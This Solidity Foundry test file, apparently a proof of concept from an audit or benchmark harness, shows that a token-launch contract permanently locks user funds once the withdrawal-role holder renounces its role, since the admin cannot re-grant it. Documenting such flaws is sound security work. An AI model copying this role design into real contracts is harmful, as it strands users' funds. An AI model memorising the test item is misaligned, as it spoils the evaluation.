// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_530_L09_r1 is ExhibitHarness {
    function _setupCompletedGroup() internal returns (bytes32 groupId) {
        groupId = keccak256("lockGroup");

        CurrencyConfig memory cfg = CurrencyConfig({
            tokenPriceBps: 1 * 10 ** currency.decimals(),
            isEnabled: true
        });

        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });

        vm.prank(manager);
        launch.createLaunchGroup(groupId, address(currency), cfg, settings);

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: keccak256("lockPart"),
            userId: keccak256("lockUser"),
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));
        uint256 amount = _getCurrencyAmount(groupId, address(currency), req.tokenAmount);

        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();

        vm.prank(manager);
        launch.setLaunchGroupStatus(groupId, LaunchGroupStatus.COMPLETED);
    }

    function _assertWithdrawReverts(uint256 amount) internal {
        vm.prank(testWithdrawalAddress);
        (bool ok,) = address(launch).call(
            abi.encodeCall(Launch.withdraw, (address(currency), amount))
        );
        assertFalse(ok, "withdraw succeeded after role removal");
    }

    function _assertAdminCannotGrant(bytes32 withdrawalRole) internal {
        vm.prank(admin.addr);
        (bool ok,) = address(launch).call(
            abi.encodeCall(Launch.grantRole, (withdrawalRole, admin.addr))
        );
        assertFalse(ok, "admin could re-grant WITHDRAWAL_ROLE");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _attacker(testWithdrawalAddress);
        _protocol(address(launch));

        bytes32 withdrawalRole = launch.WITHDRAWAL_ROLE();
        _setupCompletedGroup();

        uint256 fullWithdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertGt(fullWithdrawable, 0, "no withdrawable funds");

        vm.prank(testWithdrawalAddress);
        bool okBefore = _probe(
            "withdraw",
            address(launch),
            abi.encodeCall(Launch.withdraw, (address(currency), 1))
        );
        assertTrue(okBefore, "legitimate withdraw before attack failed");

        vm.prank(testWithdrawalAddress);
        launch.renounceRole(withdrawalRole, testWithdrawalAddress);
        assertFalse(
            launch.hasRole(withdrawalRole, testWithdrawalAddress),
            "withdrawal role not removed"
        );

        vm.prank(testWithdrawalAddress);
        bool okAfter = _probe(
            "withdraw",
            address(launch),
            abi.encodeCall(Launch.withdraw, (address(currency), 2))
        );
        assertFalse(okAfter, "fresh withdraw succeeded after role removal");

        _assertWithdrawReverts(0);
        _assertWithdrawReverts(1);
        _assertWithdrawReverts(launch.getWithdrawableAmountByCurrency(address(currency)));

        _assertAdminCannotGrant(withdrawalRole);

        assertEq(
            launch.getWithdrawableAmountByCurrency(address(currency)),
            fullWithdrawable - 1,
            "withdrawable amount changed unexpectedly"
        );
        assertGt(currency.balanceOf(address(launch)), 0, "no funds remain locked");
    }
}
